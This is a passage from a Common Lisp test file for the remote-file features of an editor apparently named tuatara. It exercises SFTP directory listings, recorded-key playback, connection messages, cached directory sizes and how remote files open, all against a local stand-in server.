                      20))
        (is equal '("inner.txt") (marked-names sub))
        (is equal '("x.txt") (marked-names aside))))))

(define-test (remote-files recorded-keys-stop-where-the-place-is-not-reached)
  ;; a play whose g p, RET, h, g l or g h does not get there stops before the next key, however many plays were asked
  ;; for: nothing there, an answer or a listing that comes late, which moves the list after the play, or is given up
  ;; with C-g and then moves nothing
  (with-lists-there (there top)
    (put-file (concatenate 'string there "sub/a.txt") "x")
    (put-file (ensure-directories-exist (concatenate 'string there "aside/x.txt")) "x")
    (let ((sub (concatenate 'string top "sub/")) (aside (concatenate 'string top "aside/")) (said nil))
      (labels ((played (keys &key before after)
                 (kill-remote-lists)
                 (setf said nil)
                 (apply #'remote-session
                        (append (list (list-there-keys top) (list :until (remote-list-on top nil)))
                                before (play-steps keys) (list (lambda () (setf said (said-now)))) after))
                 (true (search "topped" said) "~s: ~a" keys said)
                 (dolist (directory (list top sub aside))
                   (is equal '() (marked-names directory) "~s in ~a" keys directory))))
        (dolist (argument '(1 50))
          (played (list (format nil "~a d" (goto-path-keys "nowhere")) argument))
          (true (search "nothing is there" said) "~a" said))
        (call-with-answers-held
         (concatenate 'string there "sub")
         (lambda (release)
           (played (list (format nil "~a d" (goto-path-keys "sub")) 50)
                   :after (list release (list :until (remote-list-on sub nil) 10)))))
        (true (funcall (remote-list-of sub)) "the list goes there after the play")
        (call-with-answers-held
         (concatenate 'string there "sub")
         (lambda (release)
           (played (format nil "~a d" (goto-path-keys "sub"))
                   :after (list "C-g" release (list :wait 0.5) (lambda () (true (funcall (remote-list-on top nil))))))))
        (false (funcall (remote-list-of sub)))
        ;; what the place is known at once, its entries late: a new list, one there already with point on another
        ;; entry, and each of the other keys that go somewhere
        (call-with-listings-held
         (lambda (hold)
           (flet ((late (path keys &rest before)
                    (played keys :before (append before (list (lambda () (funcall hold path))))
                                 :after (list (lambda () (funcall hold nil)) (list :wait 0.3)))
                    (true (search "still being read" said) "~s: ~a" keys said)))
             (let ((in-sub (concatenate 'string there "sub")) (in-aside (concatenate 'string there "aside"))
                   (inside (list :until (remote-list-on aside nil))) (back (list :until (remote-list-on top "aside"))))
               (late in-sub (format nil "~a d" (goto-path-keys "sub")))
               (late in-sub (format nil "~a d" (goto-path-keys "sub/inner.txt"))
                     (goto-path-keys "sub") (list :until (remote-list-on sub "a.txt"))
                     (goto-path-keys (concatenate 'string there "plain.txt"))
                     (list :until (remote-list-on top "plain.txt")))
               (late in-aside "RET d")
               (late there "h d" "RET" inside)
               (late in-aside "g l d" "RET" inside "h" back)
               (late (tuatara.defaults::remote-real-path "box" "") "g h d")))))))))

(define-test (remote-files keys-recorded-wait-for-the-place-gone-to)
  ;; while keys are recorded, g p and RET wait for the place as they do in a play, so that the next key marks an entry
  ;; there; one still late is told of, and the keys then act on the list as it is
  (with-lists-there (there top)
    (put-file (concatenate 'string there "sub/a.txt") "x")
    (put-file (ensure-directories-exist (concatenate 'string there "aside/x.txt")) "x")
    (let ((sub (concatenate 'string top "sub/")) (aside (concatenate 'string top "aside/")) (said nil)
          (tuatara.defaults::*rimu-read-wait* 0.001))
      (flet ((recorded (keys &rest after)
               (kill-remote-lists)
               (apply #'remote-session (list-there-keys top) (list :until (remote-list-on top nil))
                      "C-x (" keys (lambda () (setf said (said-now))) (append after (list "d" "C-x )")))))
        (sb-int:encapsulate 'tuatara.defaults::remote-listing 'slow
                            (lambda (function &rest arguments) (sleep 0.3) (apply function arguments)))
        (unwind-protect
             (let ((tuatara.defaults::*save-wait* 10))
               (recorded (goto-path-keys "sub"))
               (is equal '("a.txt") (marked-names sub))
               (recorded "RET")
               (is equal '("x.txt") (marked-names aside)))
          (sb-int:unencapsulate 'tuatara.defaults::remote-listing 'slow))
        (let ((tuatara.defaults::*save-wait* 0.1))
          (call-with-answers-held
           (concatenate 'string there "sub")
           (lambda (release)
             (recorded (goto-path-keys "sub") release (list :until (remote-list-on sub nil) 10))
             (true (search "Keys recorded now act on the list as it is" said) "~a" said)))
          (call-with-listings-held
           (lambda (hold)
             (funcall hold (concatenate 'string there "aside"))
             (recorded "RET" (lambda () (funcall hold nil)) (list :until (remote-list-on aside "x.txt") 10))
             (true (search "Keys recorded now act on the list as it is" said) "~a" said))))))))

(define-test (remote-files recorded-keys-stop-at-a-machine-not-reached)
  ;; a machine that refuses, one still connecting and one that asks for a password: the play stops, the next key marks
  ;; nothing in the list left, and the question is left to you, its answer none of the recorded keys
  (dolist (kind '(:refuses :slow :asks))
    (with-stand-in-sftp (dir log :before (ecase kind
                                           (:refuses "echo 'port 22: Connection refused' >> \"$own\"; exit 255")
                                           (:slow "sleep 2")
                                           (:asks (asking-before dir "me@box's password: "))))
      (let ((here (namestring dir)) (said nil) (list-here nil))
        (put-file (merge-pathnames "plain.txt" dir) "x")
        (unwind-protect
             (progn
               (setf said (apply #'session-messages
                                 (append (list (list-there-keys here)
                                               (list :until (lambda ()
                                                              (setf list-here (funcall (remote-list-on here nil))))))
                                         (play-steps (format nil "~a d" (goto-path-keys
                                                                         (concatenate 'string "/ssh:box:" here))))
                                         (when (eq kind :asks)
                                           (list (list :until #'minibuffer-up-p 20) "C-g" (list :wait 0.3))))))
               (true (search "stopped" said) "~(~a~): ~a" kind said)
               (true list-here)
               (is equal '() (marked-names here) "~(~a~)" kind)
               (when (eq kind :asks)
                 (false (probe-file (merge-pathnames "said" dir)) "no recorded key answered the question")))
          (kill-remote-lists)
          (rimu-forget))))))

(define-test (remote-files connecting-said-to-who-comes-later)
  ;; the path typed there is given up before a connection has taken long enough to be told of, and another one asked
  ;; for after that, while it is still being made: that it is, is said then
  (with-stand-in-sftp (dir log :before "sleep 5")
    (let* ((here (namestring dir)) (there (concatenate 'string "/ssh:box:" here)) (early nil) (said nil))
      (unwind-protect
           (remote-session (list-there-keys here) (list :until (remote-list-on here nil))
                           (format nil "g p ~a" (typed-keys there)) (list :until (lambda () (probe-file log)) 10)
                           "C-g" (list :wait 2) (lambda () (setf early (said-now)))
                           (goto-path-keys there)
                           (list :until (lambda () (setf said (equal "Connecting to box..." (said-now)))) 2.5))
        (kill-remote-lists)
        (rimu-forget))
      (is equal "Quit" early)
      (true said))))

(define-test (remote-files sizes-there-given-by-their-own-thread)
  ;; whether the sizes are wanted is asked by other threads too, those waiting for the same connection: that only
  ;; looks, and gives the lists nothing, though a size found has not been given yet
  (with-lists-there (there top)
    (dolist (name '("aa/" "bb/" "cc/")) (ensure-directories-exist (concatenate 'string there name)))
    (let ((walks 0) (asked nil) (given-by '()) (other nil))
      (sb-int:encapsulate 'tuatara.defaults::remote-tree-size 'asked
                          (lambda (inner host directory &rest arguments &key wanted &allow-other-keys)
                            (when (= 3 (incf walks))
                              ;; long enough for the lists to be given the size found before
                              (sleep 1)
                              (sb-thread:join-thread
                               (sb-thread:make-thread (lambda ()
                                                        (setf other sb-thread:*current-thread*
                                                              asked (multiple-value-list (funcall wanted)))))))
                            (apply inner host directory arguments)))
      (sb-int:encapsulate 'tuatara.defaults::rimu-column-ready 'by
                          (lambda (inner &rest arguments)
                            (push sb-thread:*current-thread* given-by)
                            (apply inner arguments)))
      (unwind-protect
           (remote-session (list-there-keys top) (list :until (remote-list-on top nil)) "S"
                           (list :until (lambda () asked) 20) (list :wait 0.3))
        (sb-int:unencapsulate 'tuatara.defaults::rimu-column-ready 'by)
        (sb-int:unencapsulate 'tuatara.defaults::remote-tree-size 'asked))
      (is equal '(t) asked "still wanted")
      (true given-by)
      (false (member other given-by)))))

(define-test (remote-files connecting-said-while-someone-waits)
  ;; typing a name there has the listing offered make the connection: with it given up in the question, or with the
  ;; path gone to and that given up, Quit stays; not given up, the connection is told of though the listing is not
  ;; wanted any more, and the words go once it is made
  (dolist (given-up '(:in-the-question :once-gone nil))
    (with-stand-in-sftp (dir log :before "sleep 4")
      (let* ((here (namestring dir)) (there (concatenate 'string "/ssh:box:" here)) (shown nil))
        (flet ((message-now () (tuatara.command:editor-message tuatara.command:*editor*))
               (looking-p () (find-if (lambda (job) (search "looking for" (tuatara.runtime:job-told job)))
                                      tuatara.runtime:*jobs*)))
          (unwind-protect
               (progn
                 (apply #'remote-session (list-there-keys here) (list :until (remote-list-on here nil))
                        (format nil "g p ~a" (typed-keys there))
                        ;; the stand-in is started: by the listing
                        (list :until (lambda () (probe-file log)) 10)
                        (ecase given-up
                          (:in-the-question
                           (list "C-g" (list :wait 2.5) (lambda () (setf shown (message-now)))))
                          (:once-gone
                           (list "C-j" (list :until #'looking-p 10) "C-g" (list :wait 2.5)
                                 (lambda () (setf shown (message-now)))))
                          ((nil)
                           (list "C-j" (list :until (lambda () (equal "Connecting to box..." (message-now))) 10)
                                 (list :until (remote-list-on there nil) 20) (list :wait 0.3)
                                 (lambda () (setf shown (message-now)))))))
                 (is equal (and given-up "Quit") shown "~(~a~)" given-up))
            (kill-remote-lists)
            (rimu-forget)))))))

(define-test (remote-files rimu-path-there-given-up-says-nothing)
  ;; a machine that answers while another path is being typed, which gives its own up: what is said of the other path
  ;; stays in the echo area, that a connection was made put off till then and no longer said
  (with-stand-in-sftp (dir log :before "sleep 4")
    (let ((here (namestring dir)) (shown nil) (seconds tuatara.defaults::*ssh-connecting-seconds*))
      (flet ((ended-p () (notany (lambda (job) (search "looking for" (tuatara.runtime:job-told job)))
                                 (remove-if-not #'tuatara.runtime:job-running-p tuatara.runtime:*jobs*))))
        (unwind-protect
             (remote-session (lambda ()
                               ;; for every thread; said once the second question is open
                               (setf tuatara.defaults::*ssh-connecting-seconds* 2.5))
                             (list-there-keys here) (list :until (remote-list-on here nil))
                             (goto-path-keys (concatenate 'string "/ssh:box:" here)) "g p"
                             (list :until #'ended-p 20) (list :wait 0.3)
                             (format nil "~a C-j" (typed-keys "nowhere-at-all")) (list :wait 0.5)
                             (lambda ()
                               (setf shown (tuatara.command:editor-message tuatara.command:*editor*))
                               (true (funcall (remote-list-on here nil)))))
          (setf tuatara.defaults::*ssh-connecting-seconds* seconds)
          (kill-remote-lists)
          (rimu-forget)))
      (true (search "nothing is there" (or shown "")) "shown: ~a" shown))))

(define-test (remote-files rimu-path-there-hidden-by-a-filter)
  ;; a file there that a search filter hides is said to be there, the filter kept
  (with-lists-there (there top)
    (let ((said (session-messages (list-there-keys top) (list :until (remote-list-on top nil))
                                  "C-x / s t o - RET" (goto-path-keys "plain.txt")
                                  (list :until (lambda () (search "is there" (messages-since-step))) 10)
                                  (lambda () (true (tuatara.defaults::list-filters-on-p (remote-rimu-buffer)))))))
      (true (search "plain.txt is there, but a search filter hides it" said) "~a" said))))

(define-test (remote-files rimu-path-reason-seen-in-a-narrow-frame)
  ;; at 80 columns the reason a machine gives is seen, the place named once at most, and *Messages* has it whole
  (flet ((shown (path until)
           (let ((tuatara-user:*modal-editing* nil) (row nil))
             (auto-save-session
              (list (list-there-keys (namestring (uiop:temporary-directory)))
                    (list :until (lambda ()
                                   (tuatara.defaults::rimu-list-p (session-buffer tuatara.command:*editor*))))
                    (goto-path-keys path)
                    (list :until (lambda () (search until (messages-since-step))) 20)
                    (lambda () (setf row (tuatara.command:editor-message tuatara.command:*editor*))))
              :width 80 :height 20)
             (subseq row 0 (min 80 (length row))))))
    (with-stand-in-sftp (dir log :before (format nil "echo 'ssh: connect to host ~a port 22: Connection refused' ~
                                                      >> \"$own\"; exit 255"
                                                 "a-long-name.of-a-machine.example.org"))
      (let ((row (shown "/ssh:a-long-name.of-a-machine.example.org:/etc/hosts" "Connection refused")))
        (true (search "ssh's log (may quote the server): ssh: " row) "~a" row)
        (true (search "Connection refused" row) "~a" row)
        (true (>= 1 (cl-ppcre:count-matches "/ssh:" row)))))
    (with-lists-there (there top)
      (let ((closed (concatenate 'string there "closed/")))
        (put-file (ensure-directories-exist (concatenate 'string closed "x.txt")) "x")
        (sb-posix:chmod closed 0)
        (unwind-protect
             (let ((row (shown (concatenate 'string top "closed/x.txt") "permission denied")))
               (is eql 0 (search "permission denied" row) "~a" row)
               (true (>= 1 (cl-ppcre:count-matches "/ssh:" row))))
          (sb-posix:chmod closed #o755)))
      ;; a long path that names nothing leaves room for the words, and is whole in *Messages*
      (let ((path (format nil "~a~a" top (make-string 90 :initial-element #\n))) (start (messages-mark)))
        (true (search "nothing is there" (shown path "nothing is there")))
        (true (search (format nil "~a: nothing is there" path) (messages-since start)))))))

(define-test (remote-files ssh-said-in-few-words)
  ;; the last line of ssh's log, its middle left out when long, its control characters gone; NIL for an empty log
  (flet ((brief (log) (tuatara.defaults::ssh-said-briefly (list (list nil log "")))))
    (is equal "ssh's log (may quote the server): last" (brief (format nil "first~%last~%~%")))
    (is equal "ssh's log (may quote the server): a[2Jb" (brief (format nil "a~c[2Jb" (code-char 27))))
    (is equal nil (brief ""))
    (let ((long (brief (format nil "start~a end" (make-string 100 :initial-element #\m)))))
      (true (uiop:string-prefix-p "ssh's log (may quote the server): start" long))
      (true (uiop:string-suffix-p long " end"))
      (is = 80 (length long)))))

(define-test (remote-files rimu-path-there-of-a-kind-not-told)
  ;; a server that gives no permissions does not say what a place is: it is listed as a directory, not in the one
  ;; above
  (with-lists-there (there top)
    (let ((landed nil))
      (sb-int:encapsulate 'tuatara.defaults::remote-attributes 'untold
                          (lambda (inner host asked &rest arguments)
                            (let ((attributes (copy-list (apply inner host asked arguments))))
                              (remf attributes :permissions)
                              attributes)))
      (unwind-protect
           (remote-session (list-there-keys top) (list :until (remote-list-on top nil))
                           (goto-path-keys "sub")
                           (list :until (lambda ()
                                          (setf landed (funcall (remote-list-on (concatenate 'string top "sub/") nil))))
                                 10))
        (sb-int:unencapsulate 'tuatara.defaults::remote-attributes 'untold))
      (true landed))))

(define-test (remote-files ssh-connecting-not-said-once-stopped)
  ;; work asked to stop as it comes to say that it connects says nothing: Quit stays in the echo area
  (dolist (stopped '(t nil))
    (let ((job nil) (go-on nil) (shown nil))
      (remote-session
       (lambda ()
         (setf job (tuatara.defaults::work-later
                    nil "connecting"
                    (lambda ()
                      (sb-sys:without-interrupts
                        (loop until go-on do (sleep 0.01))
                        (tuatara.defaults::say-connecting "box" (tuatara.defaults::remote-work-wanted))))
                    #'identity :failed #'identity))
         (tuatara.command:message "Quit")
         (when stopped (setf (car (tuatara.runtime:job-cancel job)) t))
         (setf go-on t))
       (list :until (lambda () (not (tuatara.runtime:job-running-p job))) 10) (list :wait 0.3)
       (lambda () (setf shown (tuatara.command:editor-message tuatara.command:*editor*))))
      (is equal (if stopped "Quit" "Connecting to box...") shown))))

(define-test (remote-files rimu-jump-lists-the-directory-there)
  ;; C-x C-j in the buffer of a file there lists its directory there, never the copy's directory here
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (name (concatenate 'string "/ssh:box:" there "notes.txt")))
          (alexandria:write-string-into-file "first" (merge-pathnames "notes.txt" dir))
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                 "C-x C-j" (list :until (remote-list-of (concatenate 'string "/ssh:box:" there))))
                 (true (funcall (remote-list-of (concatenate 'string "/ssh:box:" there)))))
            (kill-remote-lists)
            (kill-remote-buffers))))))

(define-test (remote-files sizes-column-there)
  ;; S in a list of a directory there sums each directory below through the connection: a file of two names counted
  ;; for each, a link not followed; the walk alone gives the same sum
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (put-file (ensure-directories-exist (merge-pathnames "sub/deeper/b.txt" dir))
                    (make-string 50 :initial-element #\b))
          (put-file (merge-pathnames "sub/a.txt" dir) (make-string 100 :initial-element #\a))
          (sb-posix:link (concatenate 'string there "sub/a.txt") (concatenate 'string there "sub/twin.txt"))
          (sb-posix:symlink "../.." (concatenate 'string there "sub/up"))
          (put-file (merge-pathnames "c.txt" dir) "seven..")
          (is = 250 (tuatara.defaults::remote-tree-size "box" (concatenate 'string there "sub/")))
          (false (tuatara.defaults::remote-tree-size "box" (concatenate 'string there "sub/") :wanted (constantly nil)))
          (unwind-protect
               (flet ((cells ()
                        (let* ((list (remote-rimu-buffer))
                               (listing (and list (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-listing))))
                          (and listing (gethash :sizes (tuatara.defaults::rimu-listing-cells listing))))))
                 (remote-session (format nil "C-x C-f C-a C-k ~a C-j"
                                         (typed-keys (concatenate 'string "/ssh:box:" there)))
                                 (list :until #'remote-list-read)
                                 "S" (list :until (lambda ()
                                                    (let ((cells (cells)))
                                                      (and (vectorp cells)
                                                           (not (find tuatara.defaults::+rimu-size-unknown+
                                                                      cells)))))))
                 (let* ((list (remote-rimu-buffer))
                        (entries (tuatara.defaults::rimu-listing-entries
                                  (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-listing))))
                   (false (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-toggle-sizes list))
                   (true (tuatara.defaults::rimu-sizes-p list))
                   (flet ((size-of (name)
                            (car (aref (cells) (position name entries :key #'tuatara.io:listed-name :test #'string=)))))
                     (is string= (tuatara.defaults::rimu-size-words 250) (size-of "sub"))
                     (is string= (tuatara.defaults::rimu-size-words 7) (size-of "c.txt")))))
            (kill-remote-lists))))))

(define-test (remote-files sizes-there-kept-going-in-and-out)
  ;; S in a list there, then into a directory and back out: each list shows its sizes, and Documents is walked
  ;; again for the list come back to
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (top (format nil "/ssh:box:~a" there))
               (documents (format nil "/ssh:box:~aDocuments/" there))
               (walks 0))
          (put-file (ensure-directories-exist (merge-pathnames "Documents/big/b.txt" dir))
                    (make-string 300 :initial-element #\b))
          (put-file (merge-pathnames "Documents/c.txt" dir) "seven..")
          (sb-int:encapsulate 'tuatara.defaults::remote-tree-size 'count
                              (lambda (remote-tree-size host directory &rest arguments)
                                (when (equal directory (concatenate 'string there "Documents/")) (incf walks))
                                (apply remote-tree-size host directory arguments)))
          (unwind-protect
               (remote-session (format nil "C-x C-f C-a C-k ~a C-j" (typed-keys top)) (list :until #'remote-list-read)
                               "S" (list :until (rimu-size-shown top "Documents" 307) 20)
                               "RET" (list :until (rimu-size-shown documents "big" 300) 20)
                               "h" (list :until (rimu-size-shown top "Documents" 307) 20))
            (sb-int:unencapsulate 'tuatara.defaults::remote-tree-size 'count)
            (kill-remote-lists))
          (is = 2 walks "Documents walked for each list of its directory")
          (true (nth-value 1 (gethash documents tuatara.defaults::*rimu-sizes*)) "the size of a whole walk there kept")
          (rimu-forget)))))

(define-test (remote-files sizes-walk-there-says-when-whole)
  ;; the walk there gives true as its second value only when it read every directory below whole: not past the
  ;; depth it goes to, not when a listing was cut short, not when the server refused a directory
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (sub (concatenate 'string there "sub/"))
               (closed (concatenate 'string sub "closed/")))
          (put-file (ensure-directories-exist (merge-pathnames "sub/deeper/b.txt" dir))
                    (make-string 50 :initial-element #\b))
          (put-file (ensure-directories-exist (merge-pathnames "sub/closed/c.txt" dir)) "seven..")
          (put-file (merge-pathnames "sub/a.txt" dir) (make-string 100 :initial-element #\a))
          (flet ((walk () (multiple-value-list (tuatara.defaults::remote-tree-size "box" sub))))
            (is equal '(157 t) (walk) "a walk that read everything")
            (let ((tuatara.defaults::*remote-tree-depth* 0))
              (is equal '(100 nil) (walk) "a walk that left out what lies too deep"))
            (let ((tuatara.defaults::*sftp-most-listed* 1))
              (false (second (walk)) "a walk of a listing cut short said to be whole"))
            (sb-posix:chmod closed 0)
            (unwind-protect
                 (is equal '(150 nil) (walk) "a walk the server refused a directory")
              (sb-posix:chmod closed #o755)))))))

(define-test (remote-files sizes-there-kept-only-when-whole)
  ;; the size of a walk there is kept only when the walk says it read every directory below
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (top (format nil "/ssh:box:~a" there))
               (documents (format nil "/ssh:box:~aDocuments/" there))
               (whole nil)
               (kept-of-part nil)
               (kept-of-whole nil))
          (put-file (ensure-directories-exist (merge-pathnames "Documents/big/b.txt" dir))
                    (make-string 300 :initial-element #\b))
          (sb-int:encapsulate 'tuatara.defaults::remote-tree-size 'whole
                              (lambda (remote-tree-size &rest arguments)
                                (values (apply remote-tree-size arguments) whole)))
          (flet ((kept-p () (nth-value 1 (gethash documents tuatara.defaults::*rimu-sizes*)))
                 (settled () (and (not (rimu-sizes-walking-p)) (funcall (rimu-size-shown top "Documents" 300)))))
            (unwind-protect
                 (remote-session (format nil "C-x C-f C-a C-k ~a C-j" (typed-keys top))
                                 (list :until #'remote-list-read)
                                 "S" (list :until #'settled 20)
                                 (list :until (lambda () (setf kept-of-part (kept-p) whole t)))
                                 "S" "S" (list :until (lambda () (and (settled) (kept-p))) 20)
                                 (list :until (lambda () (setf kept-of-whole (kept-p)) t)))
              (sb-int:unencapsulate 'tuatara.defaults::remote-tree-size 'whole)
              (rimu-forget)
              (kill-remote-lists)))
          (false kept-of-part "the size of a walk that left something out kept")
          (true kept-of-whole "the size of a whole walk kept")))))

(define-test (remote-files save-there-forgets-sizes-above)
  ;; saving a copy of a file on another machine forgets the sizes kept of the directories above the file there
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (file (concatenate 'string there "Documents/notes.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (documents (format nil "/ssh:box:~aDocuments/" there)))
          (alexandria:write-string-into-file "first" (ensure-directories-exist file))
          (flet ((kept-p () (nth-value 1 (gethash documents tuatara.defaults::*rimu-sizes*))))
            (unwind-protect
                 (progn
                   (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                   (list :until (lambda ()
                                                  (tuatara.defaults::rimu-keep-size
                                                   documents (tuatara.io:path-stamp there :follow nil) 5)
                                                  (kept-p)))
                                   "M->" (typed-keys " more") "C-x C-s"
                                   (list :until (lambda () (string= "first more" (file-text file)))))
                   (false (kept-p) "the size of Documents there kept after a file in it was saved"))
              (rimu-forget)
              (kill-remote-buffers)))))))

(define-test (remote-files send-taken-in-forgets-sizes-above)
  ;; a size counted while a saved copy was being sent there, after the save itself forgot it, is forgotten once the
  ;; send is taken in
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (file (concatenate 'string there "Documents/notes.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (documents (format nil "/ssh:box:~aDocuments/" there))
               (kept-while-sent nil))
          (alexandria:write-string-into-file "first" (ensure-directories-exist file))
          (flet ((kept-p () (nth-value 1 (gethash documents tuatara.defaults::*rimu-sizes*))))
            (sb-int:encapsulate 'tuatara.defaults::send-remote-copy 'count-meanwhile
                                (lambda (send-remote-copy job)
                                  (tuatara.defaults::rimu-keep-size
                                   documents (tuatara.io:path-stamp there :follow nil) 5)
                                  (setf kept-while-sent (kept-p))
                                  (funcall send-remote-copy job)))
            (unwind-protect
                 (progn
                   (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                   "M->" (typed-keys " more") "C-x C-s"
                                   (list :until (lambda () (string= "first more" (file-text file))))
                                   (list :until (lambda () (not (kept-p))) 10))
                   (true kept-while-sent "a size kept while the copy was sent")
                   (false (kept-p) "the size of Documents there kept after the send was taken in"))
              (sb-int:unencapsulate 'tuatara.defaults::send-remote-copy 'count-meanwhile)
              (rimu-forget)
              (kill-remote-buffers)))))))

(define-test (remote-files home-and-last-directory-there)
  ;; g h in a list of a directory there lists the home directory there, as the server names it; g l goes back and
  ;; forth within the machine, and to a directory of another machine in a list of its own
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (top (format nil "/ssh:box:~a" there))
               (sub (format nil "/ssh:box:~asub/" there))
               (local (concatenate 'string there "sub/"))
               (home (format nil "/ssh:box:~a" (tuatara.io:slash-ended (tuatara.defaults::remote-real-path "box" "")))))
          (put-file (ensure-directories-exist (merge-pathnames "sub/x.txt" dir)) "x")
          (unwind-protect
               (progn
                 ;; the only directory there is the first entry
                 (remote-session (format nil "C-x C-f C-a C-k ~a C-j" (typed-keys top)) (list :until #'remote-list-read)
                                 "RET" (list :until (remote-list-of sub))
                                 "g l" (list :until (remote-list-of top))
                                 "g l" (list :until (remote-list-of sub)))
                 (let ((list (funcall (remote-list-of sub))))
                   (is equal top (car (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-last-directory)))
                   (remote-session (format nil "C-x b ~a RET" (typed-keys (tuatara.buffer:buffer-name list)))
                                   "g h" (list :until (remote-list-of home)))
                   (is string= home (tuatara.defaults::rimu-list-directory list))
                   (is equal sub (car (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-last-directory)))
                   ;; a directory of another machine, the disk here, listed in a list of its own
                   (setf (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-last-directory) (list local))
                   (remote-session (format nil "C-x b ~a RET" (typed-keys (tuatara.buffer:buffer-name list)))
                                   "g l" (list :until (remote-list-of local)))
                   (is string= home (tuatara.defaults::rimu-list-directory list))
                   (tuatara.buffer:kill-buffer (funcall (remote-list-of local)))))
            (kill-remote-lists))))))

(define-test (remote-files marks-there-in-other-directories)
  ;; files marked in two other directories on the server are counted in the list's header and taken by C, never
  ;; looked for on the disk here
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (keys (list (format nil "/ssh:box:~aone/a.txt" there) (format nil "/ssh:box:~atwo/b.txt" there))))
          (put-file (ensure-directories-exist (merge-pathnames "one/a.txt" dir)) "a")
          (put-file (ensure-directories-exist (merge-pathnames "two/b.txt" dir)) "b")
          (unwind-protect
               (progn
                 (remote-session (format nil "C-x C-f C-a C-k ~a C-j" (typed-keys (concatenate 'string "/ssh:box:"
                                                                                                there)))
                                 (list :until #'remote-list-read))
                 (let ((list (remote-rimu-buffer)))
                   (dolist (key keys) (tuatara.defaults::rimu-put-mark list key #\>))
                   (is equal keys (tuatara.defaults::rimu-marked-elsewhere list))
                   (let ((f (remote-session (format nil "C-x b ~a RET" (typed-keys (tuatara.buffer:buffer-name list)))
                                            "I" "C")))
                     (true (tuatara.frontend.fake:fake-frame-showing f "2 marked in other directories"))
                     (true (tuatara.frontend.fake:fake-frame-showing-across-rows
                            f "Copy 2 files to:")))))
            (kill-remote-lists))))))

(define-test (remote-files opened-by-what-they-are)
  ;; a file there opens as one here does: a picture as its picture, its copy going with the buffer; one that looks
  ;; binary in the hex view; opened safely, in the hex view whatever it is
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (binary (concatenate 'string "/ssh:box:" there "data.bin"))
               (picture (concatenate 'string "/ssh:box:" there "photo.png"))
               (drawn (and (eq (tuatara.io:sandbox-status) :ready) (tuatara.defaults::find-image-decoder))))
          (alexandria:write-byte-vector-into-file
           (coerce #(1 0 2 0 3 0 255 254) '(vector (unsigned-byte 8))) (concatenate 'string there "data.bin"))
          (alexandria:write-byte-vector-into-file *tiny-png* (concatenate 'string there "photo.png"))
          (unwind-protect
               (progn
                 (remote-session (visit-keys binary) (list :until (lambda () (remote-buffer-of binary))))
                 (let ((buffer (remote-buffer-of binary)))
                   (true (tuatara.display:hex-view-p buffer))
                   (tuatara.buffer:kill-buffer buffer))
                 (remote-session (format nil "C-u ~a" (visit-keys picture))
                                 (list :until (lambda () (remote-buffer-of picture))))
                 (let ((buffer (remote-buffer-of picture)))
                   (false (tuatara.defaults::image-view-of buffer))
                   (true (tuatara.display:hex-view-p buffer))
                   (tuatara.buffer:kill-buffer buffer))
                 (when drawn
                   ;; where pictures are not shown: its octets, the copy kept with them
                   (remote-session (visit-keys picture)
                                   (list :until (lambda ()
                                                  (let ((buffer (remote-buffer-of picture)))
                                                    (and buffer (tuatara.display:hex-view-p buffer))))))
                   (let ((buffer (remote-buffer-of picture)))
                     (is string= "photo.png" (tuatara.buffer:buffer-name buffer))
                     (true (probe-file (tuatara.buffer:buffer-file buffer)))
                     (tuatara.buffer:kill-buffer buffer))
                   (let ((tuatara-user:*modal-editing* nil))
                     (auto-save-session (list (visit-keys picture) (list :until (lambda () (remote-buffer-of picture))))
                                        :width 120 :height 20 :cell-pixels '(10 20)))
                   (let* ((buffer (remote-buffer-of picture))
                          (copy (tuatara.buffer:buffer-local buffer :viewed-file))
                          (used nil))
                     (true (tuatara.defaults::image-view-of buffer))
                     (true (tuatara.defaults::remote-copy-p copy))
                     (is string= "photo.png" (tuatara.buffer:buffer-name buffer))
                     ;; the octets opened from the view keep the copy once the view is killed
                     (let ((tuatara-user:*modal-editing* nil))
                       (auto-save-session (list (format nil
                                                        "C-x b ~a RET M-x ~a RET"
                                                        (typed-keys "photo.png")
                                                        (typed-keys "hex-mode")))
                                          :width 120 :height 20 :cell-pixels '(10 20)))
                     (let ((octets (find-if (lambda (b)
                                              (let ((file (tuatara.buffer:buffer-file b)))
                                                (and file (equal (tuatara.io:native file) copy))))
                                            tuatara.buffer:*buffers*)))
                       (true octets)
                       (tuatara.buffer:kill-buffer buffer)
                       ;; the session that made the octets has ended, letting go of what it used: the
                       ;; octets visiting the copy still keep its entry from being cleared
                       (setf used (tuatara.io:parent-path (tuatara.io:native (tuatara.buffer:buffer-file octets))))
                       (true (tuatara.defaults::cache-directory-in-use-p used) "the copy kept for the octets")
                       (true (probe-file copy))
                       (setf buffer octets))
                     (tuatara.buffer:kill-buffer buffer)
